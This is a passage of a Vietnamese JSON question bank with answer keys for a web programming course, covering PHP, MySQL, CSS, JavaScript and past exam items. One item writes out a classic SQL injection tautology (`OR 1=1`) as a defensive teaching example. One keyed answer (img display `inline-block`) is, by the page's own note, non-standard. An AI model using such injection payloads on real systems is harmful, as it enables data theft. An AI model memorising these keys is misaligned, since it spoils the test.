   "q": "Trang sửa sản phẩm cần làm gì **trước** khi hiện form?",
   "options": [
    "DELETE sản phẩm cũ",
    "INSERT một dòng trống",
    "Gọi `session_destroy()`",
    "SELECT sản phẩm theo id rồi điền sẵn vào các ô"
   ],
   "key": [
    3
   ],
   "source": "Lab 03, phần 2 bài 3c",
   "why": "Hai pha: mở bằng **GET** thì đọc dữ liệu và điền sẵn; gửi bằng **POST** thì kiểm tra rồi `UPDATE ... WHERE id = ?`. Quên `WHERE` là sửa cả bảng.",
   "lo": "L.O.3.3"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "Vì sao không nên xóa bằng liên kết `<a href=\"d.php?id=5\">Xóa</a>`?",
   "options": [
    "GET không nên làm thay đổi dữ liệu: bot hoặc liên kết giả có thể kích hoạt việc xóa",
    "Vì GET không truyền được số",
    "Vì `<a>` không có thuộc tính href",
    "Vì MySQL cấm DELETE bằng GET"
   ],
   "key": [
    0
   ],
   "source": "Lab 03, phần 2 bài 3d",
   "why": "Nên dùng form POST kèm CSRF token, có hỏi xác nhận. Trong REST thì dùng phương thức DELETE.",
   "lo": "L.O.4.3"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "Sau khi thêm sản phẩm bằng AJAX thành công, bảng phải cập nhật mà không tải lại trang. Làm gì?",
   "options": [
    "Gọi `location.reload()`",
    "Gọi `document.write()` để viết lại bảng",
    "Trong callback, gọi lại hàm tải danh sách hoặc thêm một hàng mới vào bảng",
    "Không cần làm gì, bảng tự cập nhật"
   ],
   "key": [
    2
   ],
   "source": "Lab 03, phần 2 bài 4",
   "why": "AJAX chỉ mang dữ liệu về; việc đổi giao diện do JS làm. `location.reload()` là tải lại trang, mất ý nghĩa của AJAX.",
   "lo": "L.O.1.2"
  },
  {
   "section": "9.2 Lab 03–04: PHP, MySQL, AJAX, Web service",
   "q": "Trong một tệp API PHP, làm sao biết client gọi GET, POST, PUT hay DELETE?",
   "options": [
    "`$_REQUEST['method']`",
    "`$_SERVER['REQUEST_METHOD']`",
    "`$_GET['method']`",
    "`http_response_code()`"
   ],
   "key": [
    1
   ],
   "source": "Lab 04, phần 2 bài 2",
   "why": "Dùng với `switch`:\n```php\nswitch ($_SERVER['REQUEST_METHOD']) {\n  case 'GET':    /* danh sách */ break;\n  case 'POST':   /* thêm */ break;\n  case 'PUT':    /* sửa */ break;\n  case 'DELETE': /* xóa */ break;\n}\n```\nPHP **không có** `$_PUT`, `$_DELETE`; phải đọc `php://input`.",
   "lo": "L.O.2.1"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "Phân trang danh sách 10.000 sản phẩm nên làm ở đâu?",
   "options": [
    "Ở client, tải hết rồi ẩn bằng CSS",
    "Ở client, dùng `sessionStorage`",
    "Ở tệp `robots.txt`",
    "Ở server, dùng `LIMIT` trong SQL"
   ],
   "key": [
    3
   ],
   "source": "Bài tập lớn; ghi chú buổi 8",
   "why": "Ghi chú trên lớp nhấn mạnh **phân trang ở server**: mỗi lần chỉ lấy vài chục dòng, trang nhẹ và nhanh.",
   "lo": "L.O.4.1"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "Header và footer giống nhau ở mọi trang. Cách tổ chức nào tốt nhất?",
   "options": [
    "Chép vào từng trang",
    "Tách thành `header.php`, `footer.php` rồi `include` vào từng trang",
    "Đưa vào cơ sở dữ liệu",
    "Dùng `<iframe>` cho từng phần"
   ],
   "key": [
    1
   ],
   "source": "Tổ chức mã nguồn",
   "why": "Sửa một chỗ, mọi trang đổi theo. Đây là nguyên tắc **không lặp lại** (DRY).",
   "lo": "L.O.2.3"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "Trang PHP trắng trơn, không có thông báo. Bước đầu tiên hợp lý khi đang phát triển là gì?",
   "options": [
    "Bật `error_reporting(E_ALL); ini_set('display_errors', 1);` rồi đọc lỗi",
    "Viết lại toàn bộ trang",
    "Xóa cơ sở dữ liệu",
    "Đổi trình duyệt"
   ],
   "key": [
    0
   ],
   "source": "Gỡ lỗi",
   "why": "Lỗi cú pháp thì phải bật trong `php.ini` hoặc chạy `php -l tệp.php`. Khi đưa lên **production** phải tắt hiển thị lỗi và chỉ ghi log.",
   "lo": "L.O.4.2"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "`$_POST` rỗng dù form đã gửi. Nguyên nhân nào **không** hợp lý?",
   "options": [
    "Các ô thiếu thuộc tính `name`",
    "Form không khai báo `method=\"post\"`",
    "CSS của form bị sai màu",
    "Dữ liệu gửi dạng JSON bằng fetch"
   ],
   "key": [
    2
   ],
   "source": "Gỡ lỗi",
   "why": "Ba nguyên nhân còn lại đều làm `$_POST` rỗng. Kiểm tra nhanh bằng `var_dump($_POST)` và tab Network của trình duyệt.",
   "lo": "L.O.4.2"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "Kiểm tra dữ liệu ở client và server có vai trò thế nào?",
   "options": [
    "Client là bắt buộc; server không cần nếu client đã kiểm tra",
    "Chỉ cần một trong hai",
    "Server kiểm tra giao diện, client kiểm tra dữ liệu",
    "Client giúp phản hồi nhanh; server mới đảm bảo an toàn và là bắt buộc"
   ],
   "key": [
    3
   ],
   "source": "Kiểm tra dữ liệu",
   "why": "Người dùng có thể tắt JS hoặc gửi request bằng Postman. Ghi chú buổi 6 nhấn mạnh kiểm tra ở server là **bắt buộc** trong bài tập lớn.",
   "lo": "L.O.4.1"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "Việc nào **không** giúp trang tải nhanh hơn?",
   "options": [
    "Nén và giảm kích thước ảnh",
    "Nhúng cùng một thư viện jQuery ba lần",
    "Dùng cache cho CSS và JS",
    "Đặt script cuối trang hoặc dùng `defer`"
   ],
   "key": [
    1
   ],
   "source": "Hiệu năng",
   "why": "Nạp trùng thư viện vừa chậm, vừa có thể làm mất plugin đã gắn vào bản trước.",
   "lo": "L.O.4.3"
  },
  {
   "section": "9.3 Bài tập lớn & xây dựng website",
   "q": "Hành vi nào phù hợp khi thực hành bảo mật web?",
   "options": [
    "Thử SQL Injection trên trang của trường để kiểm tra",
    "Dùng dữ liệu người dùng thật trong bản demo công khai",
    "Chỉ thử tấn công trên hệ thống của mình hoặc nơi được cho phép, như DVWA",
    "Sao chép giao diện có bản quyền rồi ghi tên mình"
   ],
   "key": [
    2
   ],
   "source": "Đạo đức nghề nghiệp",
   "why": "Tấn công thử khi chưa được phép là vi phạm pháp luật, kể cả với ý tốt. Dữ liệu cá nhân phải được bảo vệ, hình ảnh và mã nguồn phải ghi nguồn theo giấy phép.",
   "lo": "L.O.4.3"
  },
  {
   "section": "HK251 · Câu 1",
   "q": "Để upload tệp bằng HTML form, ta dùng thẻ `<form>` kèm thuộc tính `enctype`. Giá trị đúng là gì?",
   "options": [
    "`text/file`",
    "`multimedia/form-data`",
    "`text`",
    "`multipart/form-data`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK251, câu 1 (đề không kèm đáp án, trang tự giải)",
   "why": "Upload tệp cần đủ 3 điều kiện:\n1. `method=\"POST\"`\n2. `enctype=\"multipart/form-data\"`\n3. `<input type=\"file\" name=\"...\">`\nThiếu `enctype` thì trình duyệt chỉ gửi tên tệp, `$_FILES` rỗng.\n**Tránh nhầm:** `multimedia/form-data` không tồn tại. Chữ đúng là **multipart** (nhiều phần).",
   "lo": "L.O.1.2",
   "exam": 1,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 2",
   "q": "Cho liên kết sau. Khi người dùng nhấn vào, phát biểu nào đúng?\n```html\n<a href=\"index.html\" target=\"_blank\" id=\"target\">Link</a>\n```",
   "options": [
    "Tài liệu mở trong cửa sổ cha.",
    "Tài liệu mở trong một tab mới.",
    "Tài liệu mở trong tab hiện tại.",
    "Tài liệu mở trong iframe có `id=\"target\"`."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 2 (đề không kèm đáp án, trang tự giải)",
   "why": "Nơi mở liên kết do thuộc tính `target` quyết định: `_blank` là tab mới, `_self` là tab hiện tại (mặc định), `_parent` là khung cha, `_top` là toàn cửa sổ.\n**Tránh nhầm:** `id=\"target\"` chỉ là tên định danh của chính thẻ `<a>`, đặt để gài bẫy.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 3",
   "q": "Chữ \"Hello World\" có màu gì?\n```html\n<style>\n  div p { color: red; }\n  p.special { color: blue; }\n</style>\n<div><p class=\"special\">Hello World</p></div>\n```",
   "options": [
    "Đỏ",
    "Xanh dương",
    "Không xác định",
    "Tím"
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 3 (đề không kèm đáp án, trang tự giải)",
   "why": "Tính độ ưu tiên (id, class, thẻ):\n1. `div p` = (0,0,2)\n2. `p.special` = (0,1,1)\nSo từ trái sang: 1 class thắng 0 class, nên `p.special` thắng và chữ màu **xanh dương**.\n**Tránh nhầm:** bao nhiêu thẻ cộng lại cũng không thắng được một class.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 4",
   "q": "Đoạn CSS sau làm gì?\n```css\ndiv > p { color: red; }\n```",
   "options": [
    "Tô màu mọi thẻ `<p>` nằm trong `<div>`.",
    "Chỉ tô màu thẻ `<p>` là con trực tiếp của `<div>`.",
    "Tô màu mọi `<div>` có chứa ít nhất một `<p>`.",
    "Không làm gì."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 4 (đề không kèm đáp án, trang tự giải)",
   "why": "Dấu `>` chọn **con trực tiếp**. Dấu cách (`div p`) mới chọn mọi con cháu ở mọi cấp.\nVí dụ `<div><section><p>` thì `div > p` không chọn, còn `div p` có chọn.",
   "lo": "L.O.1.2",
   "exam": 4,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 5",
   "q": "Khác biệt chính giữa `visibility: hidden` và `display: none` là gì?",
   "options": [
    "Cả hai đều xóa phần tử khỏi DOM và bố cục.",
    "`visibility: hidden` ẩn phần tử nhưng vẫn giữ chỗ; `display: none` bỏ hẳn phần tử khỏi bố cục.",
    "`display: none` chỉ ẩn chữ, còn `visibility: hidden` ẩn cả hộp.",
    "Hai khai báo giống hệt nhau, dùng thay thế cho nhau được."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 5 (đề không kèm đáp án, trang tự giải)",
   "why": "Cả hai đều làm phần tử không nhìn thấy, nhưng phần tử **vẫn còn trong DOM**, JavaScript vẫn lấy được.\n• `visibility: hidden`: để lại khoảng trống.\n• `display: none`: phần tử phía sau dồn lên.",
   "lo": "L.O.1.2",
   "exam": 5,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 6",
   "q": "Nếu một external stylesheet và một internal stylesheet cùng định nghĩa một thuộc tính cho cùng phần tử với độ ưu tiên bằng nhau, cái nào được áp dụng?",
   "options": [
    "External stylesheet luôn thắng.",
    "Cái được nạp trước (first loaded) trong tệp HTML thắng.",
    "Trình duyệt chọn ngẫu nhiên.",
    "Internal stylesheet luôn thắng.",
    "Đáp án khác"
   ],
   "key": [
    4
   ],
   "source": "Đề HK251, câu 6 (đề không kèm đáp án, trang tự giải)",
   "why": "Khi độ ưu tiên bằng nhau, quy tắc **xuất hiện sau** trong tài liệu sẽ thắng, dù là external hay internal.\n**Lưu ý:** đề này do sinh viên chép lại. Phương án B ghi \"first loaded\"; nếu đề thật ghi \"last loaded\" thì B là đáp án đúng. Trang thêm phương án E vì theo đúng câu chữ hiện có thì cả 4 đều sai.\n**Tránh nhầm:** \"internal luôn thắng external\" là sai. Đặt `<link>` sau `<style>` thì external thắng.",
   "lo": "L.O.1.2",
   "exam": 6,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 7",
   "q": "Console in ra gì?\n```js\nlet a = [1, 2, 3];\na[10] = 99;\nconsole.log(a.length);\n```",
   "options": [
    "3",
    "10",
    "11",
    "99"
   ],
   "key": [
    2
   ],
   "source": "Đề HK251, câu 7 (đề không kèm đáp án, trang tự giải)",
   "why": "`length` của mảng = **chỉ số lớn nhất + 1** = 10 + 1 = **11**. Các ô từ 3 đến 9 là ô trống, đọc ra `undefined`.",
   "lo": "L.O.1.2",
   "exam": 7,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 8",
   "q": "Kết quả là gì?\n```js\nlet a = { x: 1 };\nlet b = { x: 1 };\nconsole.log(a == b);\n```",
   "options": [
    "`true`",
    "`false`",
    "`undefined`",
    "Lỗi JavaScript"
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 8 (đề không kèm đáp án, trang tự giải)",
   "why": "Với object, `==` và `===` đều so sánh **tham chiếu**, không so nội dung. `a` và `b` là hai object khác nhau trong bộ nhớ nên kết quả là `false`.\nNếu viết `let b = a;` thì `a == b` là `true`.",
   "lo": "L.O.1.2",
   "exam": 8,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 9",
   "q": "Trong PHP, điều gì xảy ra nếu `require()` gọi tới một tệp không tồn tại?",
   "options": [
    "Script âm thầm chạy tiếp phần còn lại.",
    "Script báo warning rồi chạy tiếp.",
    "Xảy ra fatal error và script dừng ngay.",
    "Trình duyệt bỏ qua lỗi và hiển thị trang bình thường."
   ],
   "key": [
    2
   ],
   "source": "Đề HK251, câu 9 (đề không kèm đáp án, trang tự giải)",
   "why": "• `require`: thiếu tệp thì **fatal error**, dừng.\n• `include`: thiếu tệp thì **warning**, chạy tiếp.\nThêm `_once` để tệp chỉ được nạp một lần.\n**Mẹo nhớ:** require = \"bắt buộc\", thiếu là dừng.",
   "lo": "L.O.2.3",
   "exam": 9,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 10",
   "q": "Kết quả là gì?\n```php\n$a = \"10\";\n$b = 10;\necho $a == $b ? \"Y\" : \"N\";\n```",
   "options": [
    "Y",
    "N",
    "Lỗi",
    "Undefined"
   ],
   "key": [
    0
   ],
   "source": "Đề HK251, câu 10 (đề không kèm đáp án, trang tự giải)",
   "why": "`==` ép kiểu rồi mới so: chuỗi `\"10\"` thành số 10, bằng 10 nên in `Y`. Nếu dùng `===` thì khác kiểu (string và int) nên in `N`.",
   "lo": "L.O.2.1",
   "exam": 10,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 11",
   "q": "Cách đúng để xóa cookie tên \"user\" (đã đặt trước đó) trong PHP là gì?",
   "options": [
    "`unset($_COOKIE['user']);`",
    "`setcookie('user', \"\", time()-3600);`",
    "`delete_cookie('user');`",
    "`$_COOKIE['user'] = null;`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 11 (đề không kèm đáp án, trang tự giải)",
   "why": "Cookie nằm ở **trình duyệt**, nên server phải gửi header yêu cầu trình duyệt xóa. Cách làm là đặt lại cookie với thời hạn trong **quá khứ**.\n**Tránh nhầm:** `unset($_COOKIE['user'])` chỉ xóa bản sao trong biến PHP của lần chạy này. Lần sau trình duyệt vẫn gửi cookie lên.",
   "lo": "L.O.2.2",
   "exam": 11,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 12",
   "q": "Mặc định biến `$_SESSION` của PHP được lưu ở đâu?",
   "options": [
    "Trong local storage của trình duyệt.",
    "Trong một bảng riêng của MySQL.",
    "Trong chính mã PHP dưới dạng biến static.",
    "Trên server, thường trong một thư mục chứa tệp tạm."
   ],
   "key": [
    3
   ],
   "source": "Đề HK251, câu 12 (đề không kèm đáp án, trang tự giải)",
   "why": "Dữ liệu session nằm trên **server** (thư mục `session.save_path`). Trình duyệt chỉ giữ **mã phiên** trong cookie `PHPSESSID`.",
   "lo": "L.O.2.2",
   "exam": 12,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 13",
   "q": "Hàm tổng hợp nào của SQL trả về số dòng thỏa điều kiện?",
   "options": [
    "`COUNT()`",
    "`SUM()`",
    "`TOTAL()`",
    "`ROWS()`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK251, câu 13 (đề không kèm đáp án, trang tự giải)",
   "why": "`SELECT COUNT(*) FROM products WHERE price > 100;` đếm **số dòng**. `SUM(price)` cộng **giá trị** của cột.",
   "lo": "L.O.3.2",
   "exam": 13,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 14",
   "q": "`robots.txt` trên website là gì?",
   "options": [
    "Tệp để thiết kế giao diện website.",
    "Tệp hướng dẫn trình thu thập của máy tìm kiếm trang nào được truy cập, trang nào bỏ qua.",
    "Tệp lưu dữ liệu phân tích để xếp hạng SEO.",
    "Tệp định nghĩa từ khóa để xếp hạng SEO."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 14 (đề không kèm đáp án, trang tự giải)",
   "why": "`robots.txt` đặt ở thư mục gốc. Ví dụ:\n```text\nUser-agent: *\nDisallow: /admin/\n```\n**Tránh nhầm:** đây chỉ là lời đề nghị cho bot, không phải cơ chế bảo mật.",
   "lo": "L.O.1.3",
   "exam": 14,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 15",
   "q": "Xét về SEO và khả năng truy cập, thẻ liên kết nào tốt nhất?",
   "options": [
    "`<a href=\"p.html\">click here</a>`",
    "`<a href=\"p.html\">more info</a>`",
    "`<a href=\"p.html\">Web Programming Course</a>`",
    "`<a href=\"#\">Read more</a>`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK251, câu 15 (đề không kèm đáp án, trang tự giải)",
   "why": "Chữ trong liên kết (anchor text) phải **nói rõ trang đích là gì**. Máy tìm kiếm dùng nó để hiểu trang đích, còn trình đọc màn hình đọc danh sách liên kết tách khỏi ngữ cảnh.",
   "lo": "L.O.1.3",
   "exam": 15,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 16",
   "q": "Điều gì xảy ra khi cả style theo ID và theo Class cùng áp lên một phần tử?\n```html\n<style>\n  #title { color: Red; }\n  .title { color: Blue; }\n</style>\n<h1 id=\"title\" class=\"title\">Welcome to Web Programming!</h1>\n```",
   "options": [
    "Dùng style của Class.",
    "Dùng style của ID.",
    "Cả hai style bị bỏ qua.",
    "Tùy thứ tự khai báo."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 16 (đề không kèm đáp án, trang tự giải)",
   "why": "`#title` = (1,0,0) lớn hơn `.title` = (0,1,0), nên chữ màu **đỏ** dù `.title` viết sau.\n**Tránh nhầm:** chỉ xét thứ tự khai báo khi độ ưu tiên **bằng nhau**.",
   "lo": "L.O.1.2",
   "exam": 16,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 17",
   "q": "Màu chữ mặc định của thẻ tiêu đề `<h1>`–`<h6>` khi không có CSS là gì?",
   "options": [
    "`#000000`",
    "`#FFFFFF`",
    "Kế thừa từ màu nền của thẻ `<html>`.",
    "Do user agent stylesheet của trình duyệt quyết định (thường là đen)."
   ],
   "key": [
    3
   ],
   "source": "Đề HK251, câu 17 (đề không kèm đáp án, trang tự giải)",
   "why": "Khi trang không có CSS, trình duyệt dùng bộ style mặc định của nó (**user agent stylesheet**). Kết quả thường là đen, nhưng không phải giá trị cố định trong HTML, nên D chính xác hơn A.",
   "lo": "L.O.1.2",
   "exam": 17,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 18",
   "q": "Kết quả là gì?\n```php\n$x = \"10.5\";\n$y = (int)$x;\necho $y;\n```",
   "options": [
    "10",
    "10.5",
    "0",
    "Lỗi"
   ],
   "key": [
    0
   ],
   "source": "Đề HK251, câu 18 (đề không kèm đáp án, trang tự giải)",
   "why": "`(int)` cắt bỏ phần thập phân, **không làm tròn**: `\"10.5\"` thành 10, `\"10.9\"` cũng thành 10. Muốn làm tròn thì dùng `round()`.",
   "lo": "L.O.2.1",
   "exam": 18,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 19",
   "q": "Phương thức form nào nối dữ liệu vào địa chỉ trang web, ngăn cách bằng dấu hỏi?",
   "options": [
    "PUT",
    "GET",
    "POST",
    "GET, PUT"
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 19 (đề không kèm đáp án, trang tự giải)",
   "why": "GET tạo URL dạng `trang.php?ten=An&tuoi=20`: dấu `?` mở đầu, dấu `&` ngăn các cặp. POST đặt dữ liệu trong **body** của request nên không hiện trên URL.",
   "lo": "L.O.2.2",
   "exam": 19,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 20",
   "q": "Kết quả khi chạy truy vấn sau từ PHP là gì?\n```php\n$sql = \"SELECT * FROM user WHERE id = '5' OR 1=1\";\n$res = mysqli_query($conn, $sql);\n```",
   "options": [
    "Lấy an toàn người dùng có ID 5.",
    "Truy vấn lỗi cú pháp.",
    "Trả về mọi người dùng trong bảng.",
    "Báo lỗi."
   ],
   "key": [
    2
   ],
   "source": "Đề HK251, câu 20 (đề không kèm đáp án, trang tự giải)",
   "why": "`1=1` luôn đúng, nên `id='5' OR 1=1` đúng với **mọi dòng**. Đây là dạng SQL Injection kinh điển. Cách phòng: prepared statement.",
   "lo": "L.O.4.3",
   "exam": 20,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 21",
   "q": "Trong Bootstrap, lớp `.container-fluid` có tác dụng gì?",
   "options": [
    "Tạo container có chiều rộng cố định theo pixel.",
    "Ngăn trang co giãn trên điện thoại.",
    "Ép mọi nội dung vào giữa với lề lớn.",
    "Tạo container rộng hết chiều ngang của viewport."
   ],
   "key": [
    3
   ],
   "source": "Đề HK251, câu 21 (đề không kèm đáp án, trang tự giải)",
   "why": "• `.container-fluid`: luôn rộng 100%.\n• `.container`: có `max-width` cố định theo từng breakpoint và nằm giữa.",
   "lo": "L.O.1.2",
   "exam": 21,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 22",
   "q": "Vì sao AJAX được gọi là bất đồng bộ?",
   "options": [
    "Vì gửi nhiều request cùng lúc.",
    "Vì chặn các script khác cho đến khi xong.",
    "Vì trình duyệt vẫn hoạt động tiếp trong khi request đang được xử lý.",
    "Vì đồng bộ dữ liệu giữa các tab."
   ],
   "key": [
    2
   ],
   "source": "Đề HK251, câu 22 (đề không kèm đáp án, trang tự giải)",
   "why": "Request chạy nền; khi có phản hồi thì hàm callback mới được gọi. Người dùng vẫn cuộn, gõ, bấm được và trang không phải tải lại.",
   "lo": "L.O.1.2",
   "exam": 22,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 23",
   "q": "Phát biểu nào phân biệt đúng XML và JSON?",
   "options": [
    "Tên thẻ XML được bắt đầu bằng số, khóa JSON thì không.",
    "JSON cần thẻ đóng cho mỗi phần tử.",
    "JSON không phân biệt hoa thường.",
    "XML hỗ trợ thuộc tính (attribute) cho phần tử."
   ],
   "key": [
    3
   ],
   "source": "Đề HK251, câu 23 (đề không kèm đáp án, trang tự giải)",
   "why": "XML có thể viết `<product id=\"1\">…</product>`, trong đó `id` là thuộc tính. JSON chỉ có cặp khóa–giá trị.\n**Các phương án sai:** tên thẻ XML không được bắt đầu bằng số; JSON không có thẻ; JSON có phân biệt hoa thường.",
   "lo": "L.O.1.1",
   "exam": 23,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 24",
   "q": "Thuộc tính HTML nào gộp ô theo chiều ngang, qua nhiều cột?",
   "options": [
    "`rowspan`",
    "`colspan`",
    "`merge-col`",
    "`span-width`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 24 (đề không kèm đáp án, trang tự giải)",
   "why": "`<td colspan=\"2\">` chiếm **2 cột** (gộp ngang). `<td rowspan=\"2\">` chiếm **2 hàng** (gộp dọc).",
   "lo": "L.O.1.2",
   "exam": 24,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 25",
   "q": "Hàm PHP nào phải gọi trước khi lưu hoặc đọc biến session?",
   "options": [
    "`session_start()`",
    "`session_begin()`",
    "`init_session()`",
    "`start_session()`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK251, câu 25 (đề không kèm đáp án, trang tự giải)",
   "why": "`session_start()` phải nằm **đầu tệp**, trước mọi dữ liệu xuất ra, vì nó gửi cookie qua HTTP header. Phải gọi ở **mọi trang** có dùng `$_SESSION`.",
   "lo": "L.O.2.2",
   "exam": 25,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 26",
   "q": "Trong thiết kế web, mockup là gì?",
   "options": [
    "Một phiên bản website chạy được.",
    "Một prototype có đủ chức năng.",
    "Bản trình bày trực quan tĩnh của thiết kế, thể hiện bố cục, nội dung, chức năng của website.",
    "Phương pháp kiểm thử bằng cách tương tác với website."
   ],
   "key": [
    2
   ],
   "source": "Đề HK251, câu 26 (đề không kèm đáp án, trang tự giải)",
   "why": "Ba mức thường gặp:\n1. **Wireframe:** khung xương, chỉ có bố cục.\n2. **Mockup:** hình tĩnh, có màu, font, hình ảnh.\n3. **Prototype:** bấm thử được.",
   "lo": "L.O.4.1",
   "exam": 26,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 27",
   "q": "Relative URI dùng để làm gì?",
   "options": [
    "Trỏ tới tài nguyên ở server hoặc tên miền hoàn toàn khác.",
    "Trỏ tới tài nguyên dựa trên vị trí hoặc thư mục của tệp hiện tại.",
    "Định nghĩa đường dẫn cố định luôn bắt đầu từ gốc tên miền.",
    "Kết nối an toàn tới một API gateway."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 27 (đề không kèm đáp án, trang tự giải)",
   "why": "Ví dụ tệp đang ở `/shop/list.php`:\n• `detail.php` → `/shop/detail.php`\n• `../index.php` → `/index.php`\nTrỏ sang tên miền khác phải dùng địa chỉ tuyệt đối `https://...`.",
   "lo": "L.O.1.2",
   "exam": 27,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 28",
   "q": "Cú pháp đúng để nhúng một tệp JavaScript ngoài là gì?",
   "options": [
    "`<script src=\"file.js\">`",
    "`<script hr=\"file.js\">`",
    "`<js src=\"file.js\">`",
    "`<js name=\"file.js\">`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK251, câu 28 (đề không kèm đáp án, trang tự giải)",
   "why": "Dùng thẻ `<script>` với thuộc tính `src`. Khi viết đầy đủ phải có thẻ đóng: `<script src=\"file.js\"></script>`.\n**Tránh nhầm:** CSS dùng `<link href>`, còn JS dùng `<script src>`.",
   "lo": "L.O.1.2",
   "exam": 28,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 29",
   "q": "Mô tả nào đúng nhất về jQuery?",
   "options": [
    "Một CSS preprocessor.",
    "Một ngôn ngữ lập trình.",
    "Một cơ sở dữ liệu.",
    "Một mã JavaScript đơn giản dùng để thao tác DOM."
   ],
   "key": [
    3
   ],
   "source": "Đề HK251, câu 29 (đề không kèm đáp án, trang tự giải)",
   "why": "jQuery là **thư viện** viết bằng JavaScript, giúp chọn phần tử, xử lý sự kiện, tạo hiệu ứng và gọi AJAX ngắn gọn hơn.",
   "lo": "L.O.1.2",
   "exam": 29,
   "ex": "hk251"
  },
  {
   "section": "HK251 · Câu 30",
   "q": "Chức năng chính của tệp `.htaccess` là gì?",
   "options": [
    "Lưu hình ảnh và script.",
    "Cấu hình server và quản lý viết lại URL.",
    "Lưu nội dung web và cơ sở dữ liệu.",
    "Ghi nhật ký lượt truy cập."
   ],
   "key": [
    1
   ],
   "source": "Đề HK251, câu 30 (đề không kèm đáp án, trang tự giải)",
   "why": "`.htaccess` là tệp cấu hình của **Apache** cho từng thư mục. Các việc hay làm: rewrite URL, chuyển hướng 301, chặn liệt kê thư mục (`Options -Indexes`).",
   "lo": "L.O.2.3",
   "exam": 30,
   "ex": "hk251"
  },
  {
   "section": "HK211 · Câu 1",
   "q": "Trong CSS3, phần tử `<img>` có giá trị thuộc tính `display` mặc định là?",
   "options": [
    "`block`",
    "`flex`",
    "`inline-block`",
    "`inline`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK211, câu 1",
   "why": "LMS chấm **inline-block** là đúng, và ghi chú trên lớp cũng ghi như vậy: ảnh nằm cùng dòng với chữ nhưng đặt được `width`, `height`.\n**Lưu ý:** theo chuẩn CSS, giá trị tính được là `inline` (ảnh là \"replaced element\" nên vẫn đặt được kích thước). Khi thi môn này, hãy chọn `inline-block`.",
   "lo": "L.O.1.2",
   "exam": 1,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 2",
   "q": "Để upload một file sử dụng HTML Form, chúng ta phải sử dụng phần tử `<form>` cùng với thuộc tính `enctype` có giá trị là?",
   "options": [
    "`text/file`",
    "`multimedia/form-data`",
    "`text`",
    "`multipart/form-data`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 2",
   "why": "Cần `method=\"POST\"` và `enctype=\"multipart/form-data\"`. Phía PHP đọc tệp qua `$_FILES`, không phải `$_POST`.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 3",
   "q": "Phát biểu jQuery nào sau đây có tác dụng thay đổi màu nền của tất cả phần tử `span` trong trang web thành màu xanh (blue)?",
   "options": [
    "`$(\"span\").attr(\"background-color\",\"blue\");`",
    "`$(\"span\").layout(\"background-color\",\"blue\");`",
    "`$(\"span\").style(\"background-color\",\"blue\");`",
    "`$(\"span\").css(\"background-color\",\"blue\");`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK211, câu 3",
   "why": "`.css(tên, giá trị)` đặt thuộc tính CSS. `.attr()` đặt thuộc tính **HTML** (như `href`, `src`). jQuery không có `.style()` hay `.layout()`.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk211"
  },
  {
   "section": "HK211 · Câu 4",
   "q": "Trong ngôn ngữ lập trình PHP, chúng ta có thể sử dụng hàm nào sau đây để tạo cookie trên trình duyệt web của người dùng?",
